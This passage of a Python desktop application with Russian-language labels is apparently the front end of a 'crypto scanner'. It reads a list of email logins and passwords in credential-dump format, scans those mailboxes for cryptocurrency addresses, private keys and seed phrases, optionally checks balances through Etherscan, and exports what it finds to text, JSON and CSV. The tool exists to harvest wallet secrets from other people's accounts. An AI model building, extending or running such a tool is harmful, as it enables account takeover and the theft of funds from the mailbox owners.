        self.check_balance_var = tk.BooleanVar(value=False)
        ttk.Checkbutton(top_frame, text="✓ Проверять баланс найденных ключей (медленнее)", variable=self.check_balance_var).grid(row=4, column=0, columnspan=4, sticky=tk.W, padx=5, pady=5)
        
        ttk.Label(top_frame, text="Etherscan API ключ (опц.):").grid(row=5, column=0, sticky=tk.W, padx=5)
        self.etherscan_api_key_var = tk.StringVar(value="")
        ttk.Entry(top_frame, textvariable=self.etherscan_api_key_var, width=40, show="*").grid(row=5, column=1, columnspan=3, padx=5, sticky=tk.EW)
        ttk.Label(top_frame, text="(Получить бесплатно на etherscan.io/apis)", font=('Arial', 8)).grid(row=6, column=1, columnspan=3, sticky=tk.W, padx=5)
        
        btn_frame = ttk.Frame(self.root)
        btn_frame.pack(fill=tk.X, padx=5, pady=5)
        
        self.start_btn = ttk.Button(btn_frame, text="▶ Начать сканирование", command=self._start_scan)
        self.start_btn.pack(side=tk.LEFT, padx=5)
        
        self.stop_btn = ttk.Button(btn_frame, text="⏹ Остановить", command=self._stop_scan, state=tk.DISABLED)
        self.stop_btn.pack(side=tk.LEFT, padx=5)
        
        ttk.Button(btn_frame, text="📄 Очистить таблицу", command=self._clear_table).pack(side=tk.LEFT, padx=5)
        ttk.Button(btn_frame, text="💾 Сохранить результаты", command=self._save_results).pack(side=tk.LEFT, padx=5)
        ttk.Button(btn_frame, text="📊 Экспорт в CSV", command=self._export_csv).pack(side=tk.LEFT, padx=5)
        ttk.Button(btn_frame, text="📥 Скачать логи", command=self._download_logs).pack(side=tk.LEFT, padx=5)
        
        stats_frame = ttk.LabelFrame(self.root, text="Статистика в реальном времени")
        stats_frame.pack(fill=tk.X, padx=5, pady=5)
        
        stats_grid = ttk.Frame(stats_frame)
        stats_grid.pack(fill=tk.X, padx=5, pady=5)
        
        ttk.Label(stats_grid, text="Загружено аккаунтов:").grid(row=0, column=0, sticky=tk.W, padx=5)
        self.stat_loaded = tk.StringVar(value="0")
        ttk.Label(stats_grid, textvariable=self.stat_loaded, font=('Arial', 10, 'bold')).grid(row=0, column=1, sticky=tk.W, padx=5)
        
        ttk.Label(stats_grid, text="Проверено аккаунтов:").grid(row=0, column=2, sticky=tk.W, padx=5)
        self.stat_processed = tk.StringVar(value="0")
        ttk.Label(stats_grid, textvariable=self.stat_processed, font=('Arial', 10, 'bold')).grid(row=0, column=3, sticky=tk.W, padx=5)
        
        ttk.Label(stats_grid, text="Осталось аккаунтов:").grid(row=0, column=4, sticky=tk.W, padx=5)
        self.stat_left = tk.StringVar(value="0")
        ttk.Label(stats_grid, textvariable=self.stat_left, font=('Arial', 10, 'bold')).grid(row=0, column=5, sticky=tk.W, padx=5)
        
        ttk.Label(stats_grid, text="Проверено писем:").grid(row=1, column=0, sticky=tk.W, padx=5)
        self.stat_emails = tk.StringVar(value="0")
        ttk.Label(stats_grid, textvariable=self.stat_emails, font=('Arial', 10, 'bold')).grid(row=1, column=1, sticky=tk.W, padx=5)
        
        ttk.Label(stats_grid, text="Найдено адресов:").grid(row=1, column=2, sticky=tk.W, padx=5)
        self.stat_addresses = tk.StringVar(value="0")
        ttk.Label(stats_grid, textvariable=self.stat_addresses, font=('Arial', 10, 'bold'), foreground='green').grid(row=1, column=3, sticky=tk.W, padx=5)
        
        ttk.Label(stats_grid, text="Найдено приватных ключей:").grid(row=2, column=0, sticky=tk.W, padx=5)
        self.stat_priv_keys = tk.StringVar(value="0")
        ttk.Label(stats_grid, textvariable=self.stat_priv_keys, font=('Arial', 10, 'bold'), foreground='red').grid(row=2, column=1, sticky=tk.W, padx=5)
        
        ttk.Label(stats_grid, text="Найдено публичных ключей:").grid(row=2, column=2, sticky=tk.W, padx=5)
        self.stat_pub_keys = tk.StringVar(value="0")
        ttk.Label(stats_grid, textvariable=self.stat_pub_keys, font=('Arial', 10, 'bold'), foreground='blue').grid(row=2, column=3, sticky=tk.W, padx=5)
        
        ttk.Label(stats_grid, text="Найдено seed-фраз:").grid(row=2, column=4, sticky=tk.W, padx=5)
        self.stat_seeds = tk.StringVar(value="0")
        ttk.Label(stats_grid, textvariable=self.stat_seeds, font=('Arial', 10, 'bold'), foreground='purple').grid(row=2, column=5, sticky=tk.W, padx=5)
        
        self.status_var = tk.StringVar(value="Готов к работе")
        status_label = ttk.Label(self.root, textvariable=self.status_var, relief=tk.SUNKEN, anchor=tk.W)
        status_label.pack(fill=tk.X, padx=5, pady=2)
        
        progress_frame = ttk.Frame(self.root)
        progress_frame.pack(fill=tk.X, padx=5, pady=2)
        
        ttk.Label(progress_frame, text="Прогресс:").pack(side=tk.LEFT, padx=5)
        self.progress_bar = ttk.Progressbar(progress_frame, length=400, mode='determinate')
        self.progress_bar.pack(side=tk.LEFT, fill=tk.X, expand=True, padx=5)
        
        results_frame = ttk.LabelFrame(self.root, text="Найденные данные")
        results_frame.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        columns = ('Валюта', 'Название кошелька', 'Адрес', 'Приватный ключ', 'Публичный ключ', 'Seed фраза', 'Аккаунт', 'От кого', 'Тема')
        self.results_table = ttk.Treeview(results_frame, columns=columns, show='headings', height=10)
        
        self.results_table.heading('Валюта', text='Валюта')
        self.results_table.heading('Название кошелька', text='Название кошелька')
        self.results_table.heading('Адрес', text='Адрес')
        self.results_table.heading('Приватный ключ', text='Приватный ключ')
        self.results_table.heading('Публичный ключ', text='Публичный ключ')
        self.results_table.heading('Seed фраза', text='Seed фраза')
        self.results_table.heading('Аккаунт', text='Аккаунт')
        self.results_table.heading('От кого', text='От кого')
        self.results_table.heading('Тема', text='Тема письма')
        
        self.results_table.column('Валюта', width=80)
        self.results_table.column('Название кошелька', width=120)
        self.results_table.column('Адрес', width=200)
        self.results_table.column('Приватный ключ', width=150)
        self.results_table.column('Публичный ключ', width=150)
        self.results_table.column('Seed фраза', width=250)
        self.results_table.column('Аккаунт', width=150)
        self.results_table.column('От кого', width=150)
        self.results_table.column('Тема', width=200)
        
        vsb = ttk.Scrollbar(results_frame, orient="vertical", command=self.results_table.yview)
        hsb = ttk.Scrollbar(results_frame, orient="horizontal", command=self.results_table.xview)
        self.results_table.configure(yscrollcommand=vsb.set, xscrollcommand=hsb.set)
        
        self.results_table.grid(row=0, column=0, sticky='nsew')
        vsb.grid(row=0, column=1, sticky='ns')
        hsb.grid(row=1, column=0, sticky='ew')
        
        results_frame.grid_rowconfigure(0, weight=1)
        results_frame.grid_columnconfigure(0, weight=1)
        
        log_frame = ttk.LabelFrame(self.root, text="Подробный лог процесса")
        log_frame.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        self.log_text = scrolledtext.ScrolledText(log_frame, height=8, state='disabled')
        self.log_text.pack(fill=tk.BOTH, expand=True)
        
    def _select_accounts_file(self):
        filename = filedialog.askopenfilename(
            title="Выберите файл с аккаунтами",
            filetypes=[("Text files", "*.txt"), ("All files", "*.*")]
        )
        if filename:
            self.accounts_file_var.set(filename)
            
    def _load_accounts(self, filename):
        accounts = []
        try:
            with open(filename, 'r', encoding='utf-8') as f:
                for line in f:
                    line = line.strip()
                    if not line or line.startswith('#'):
                        continue
                    parts = line.split(':')
                    if len(parts) >= 2:
                        account = {
                            'login': parts[0],
                            'password': parts[1],
                            'host': parts[2] if len(parts) > 2 else None
                        }
                        accounts.append(account)
            log_to_file(f"Загружено {len(accounts)} аккаунтов из файла {filename}")
        except Exception as e:
            messagebox.showerror("Ошибка", f"Не удалось загрузить файл аккаунтов: {e}")
            log_to_file(f"Ошибка загрузки аккаунтов: {e}")
        return accounts
    
    def _start_scan(self):
        accounts_file = self.accounts_file_var.get()
        if not accounts_file or not os.path.exists(accounts_file):
            messagebox.showerror("Ошибка", "Выберите файл с аккаунтами")
            return
            
        accounts = self._load_accounts(accounts_file)
        if not accounts:
            messagebox.showerror("Ошибка", "Не найдено аккаунтов в файле")
            return
            
        days_ago = self.days_var.get()
        days_mode = self.days_mode_var.get()
        max_emails = self.max_emails_var.get() if self.max_emails_var.get() > 0 else None
        from_start = self.from_start_var.get()
        folders_str = self.folders_var.get()
        folders = [f.strip() for f in folders_str.split(',') if f.strip()]
        check_balance = self.check_balance_var.get()
        etherscan_api_key = self.etherscan_api_key_var.get().strip()
        
        self.start_btn.config(state=tk.DISABLED)
        self.stop_btn.config(state=tk.NORMAL)
        self.status_var.set("Сканирование запущено...")
        
        log_to_file(f"Пользователь начал сканирование: {len(accounts)} аккаунтов, проверка баланса: {check_balance}, Etherscan API: {'Да' if etherscan_api_key else 'Нет'}")
        
        thread = threading.Thread(
            target=self._run_scan,
            args=(accounts, days_ago, None, folders, max_emails, from_start, days_mode, check_balance, etherscan_api_key),
            daemon=True
        )
        thread.start()
        
    def _stop_scan(self):
        self.scanner.stop()
        self.status_var.set("Остановка...")
        self._log("Запрошена остановка сканирования...", 'orange')
        
    def _run_scan(self, accounts, days_ago, keywords, folders, max_emails, from_start, days_mode, check_balance, etherscan_api_key):
        try:
            found = self.scanner.scan_accounts(
                accounts=accounts,
                days_ago=days_ago,
                keywords=keywords,
                folders=folders,
                max_emails=max_emails,
                from_start=from_start,
                days_mode=days_mode,
                check_balance=check_balance,
                etherscan_api_key=etherscan_api_key
            )
            self.root.after(0, self._on_scan_complete, found)
        except Exception as e:
            self.root.after(0, self._on_scan_error, str(e))
            
    def _on_scan_complete(self, found_count):
        self._log(f"\nСканирование завершено. Найдено всего: {found_count}", 'green')
        self.status_var.set(f"Готово. Найдено: {found_count}")
        self.start_btn.config(state=tk.NORMAL)
        self.stop_btn.config(state=tk.DISABLED)
        self.progress_bar['value'] = 100
        messagebox.showinfo("Готово", f"Сканирование завершено!\nНайдено элементов: {found_count}\n\nРезультаты сохранены на рабочий стол.")
        
    def _on_scan_error(self, error):
        self._log(f"\nОшибка при сканировании: {error}", 'red')
        self.status_var.set(f"Ошибка: {error}")
        self.start_btn.config(state=tk.NORMAL)
        self.stop_btn.config(state=tk.DISABLED)
        self.progress_bar['value'] = 0
        
    def _clear_table(self):
        for item in self.results_table.get_children():
            self.results_table.delete(item)
        self._log("Таблица очищена")
        
    def _save_results(self):
        try:
            if os.path.exists(FOUND_TXT):
                shutil.copy(FOUND_TXT, os.path.join(RESULTS_DIR, 'found_wallets_backup.txt'))
            if os.path.exists(FOUND_JSON):
                shutil.copy(FOUND_JSON, os.path.join(RESULTS_DIR, 'found_wallets_backup.json'))
            
            messagebox.showinfo("Сохранено", f"Результаты сохранены в папку results:\n{FOUND_TXT}\n{FOUND_JSON}\n\nПуть: {RESULTS_DIR}")
            log_to_file(f"Результаты сохранены пользователем в {RESULTS_DIR}")
        except Exception as e:
            error_msg = f"Не удалось сохранить: {e}"
            messagebox.showerror("Ошибка", error_msg)
            log_to_file(f"Ошибка сохранения: {e}")
        
    def _export_csv(self):
        filename = filedialog.asksaveasfilename(
            defaultextension=".csv",
            filetypes=[("CSV files", "*.csv"), ("All files", "*.*")]
        )
        if not filename:
            return
            
        try:
            import csv
            with open(filename, 'w', newline='', encoding='utf-8') as f:
                writer = csv.writer(f)
                writer.writerow(['Валюта', 'Название кошелька', 'Адрес', 'Приватный ключ', 
                               'Публичный ключ', 'Seed фраза', 'Аккаунт', 'От кого', 'Тема'])
                for item in self.results_table.get_children():
                    values = self.results_table.item(item)['values']
                    writer.writerow(values)
            self._log(f"Экспортировано в {filename}", 'green')
            messagebox.showinfo("Успех", "Данные экспортированы")
            log_to_file(f"Данные экспортированы в {filename}")
        except Exception as e:
            messagebox.showerror("Ошибка", f"Не удалось экспортировать: {e}")
            
    def _download_logs(self):
        if not os.path.exists(LOG_PATH):
            messagebox.showwarning("Внимание", "Лог-файл не найден")
            return
            
        filename = filedialog.asksaveasfilename(
            defaultextension=".log",
            initialfile="crypto_scanner.log",
            filetypes=[("Log files", "*.log"), ("Text files", "*.txt"), ("All files", "*.*")]
        )
        if not filename:
            return
            
        try:
            shutil.copy(LOG_PATH, filename)
            messagebox.showinfo("Успех", f"Логи сохранены в:\n{filename}")
            log_to_file(f"Логи скачаны пользователем в {filename}")
        except Exception as e:
            messagebox.showerror("Ошибка", f"Не удалось скопировать логи: {e}")
        
    def _add_result_to_table(self, result):
        def _add():
            values = (
                result.get('Currency', ''),
                result.get('Wallet_Name', ''),
                result.get('Address', '')[:50] + '...' if len(result.get('Address', '')) > 50 else result.get('Address', ''),
                result.get('Private_Key', '')[:30] + '...' if len(result.get('Private_Key', '')) > 30 else result.get('Private_Key', ''),
                result.get('Public_Key', '')[:30] + '...' if len(result.get('Public_Key', '')) > 30 else result.get('Public_Key', ''),
                result.get('Seed_Phrase', '')[:50] + '...' if len(result.get('Seed_Phrase', '')) > 50 else result.get('Seed_Phrase', ''),
                result.get('Account', ''),
                result.get('From', '')[:30] + '...' if len(result.get('From', '')) > 30 else result.get('From', ''),
                result.get('Subject', '')[:40] + '...' if len(result.get('Subject', '')) > 40 else result.get('Subject', ''),
            )
            self.results_table.insert('', 0, values=values)
            
        if self.root:
            self.root.after(0, _add)
        
    def _log(self, message, color='black'):
        def _append():
            self.log_text.configure(state='normal')
            timestamp = datetime.now().strftime('%H:%M:%S')
            self.log_text.insert(tk.END, f"[{timestamp}] {message}\n")
            self.log_text.see(tk.END)
            self.log_text.configure(state='disabled')
            print(message)
            
        if self.root:
            self.root.after(0, _append)
            
    def _update_stats(self, metrics):
        def _update():
            total = metrics.get('total_accounts', 0)
            loaded = metrics.get('accounts_loaded', 0)
            processed = metrics.get('accounts_processed', 0)
            left = total - processed
            emails = metrics.get('emails_checked', 0)
            addresses = metrics.get('found_addresses', 0)
            priv_keys = metrics.get('found_private_keys', 0)
            pub_keys = metrics.get('found_public_keys', 0)
            seeds = metrics.get('found_seed_phrases', 0)
            
            self.stat_loaded.set(str(loaded))
            self.stat_processed.set(str(processed))
            self.stat_left.set(str(left))
            self.stat_emails.set(str(emails))
            self.stat_addresses.set(str(addresses))
            self.stat_priv_keys.set(str(priv_keys))
            self.stat_pub_keys.set(str(pub_keys))
            self.stat_seeds.set(str(seeds))
            
            self.status_var.set(
                f"Аккаунтов: {processed}/{total} | Писем: {emails} | Найдено: адресов={addresses}, ключей={priv_keys+pub_keys}, seed={seeds}"
            )
            
            if total and isinstance(total, (int, float)) and total > 0:
                progress = (processed / total) * 100
                self.progress_bar['value'] = progress
                
        if self.root:
            self.root.after(0, _update)
            
    def _update_account_progress(self, percent):
        def _update():
            self.progress_bar['value'] = percent
            self.root.update_idletasks()
            
        if self.root:
            self.root.after(0, _update)
            
    def _update_folder_stats(self, stats):
        def _update():
            folder = stats.get('folder', '')
            total = stats.get('total_msgs', 0)
            done = stats.get('done_msgs', 0)
            
            if total > 0:
                progress = (done / total) * 100
                self.progress_bar['value'] = progress
                
        if self.root:
            self.root.after(0, _update)
            
    def _update_global_progress(self, percent):
        def _update():
            self.progress_bar['value'] = percent
            self.root.update_idletasks()
            
        if self.root:
            self.root.after(0, _update)


def main():
    root = tk.Tk()
    app = App(root)
    root.mainloop()


if __name__ == "__main__":
    main()
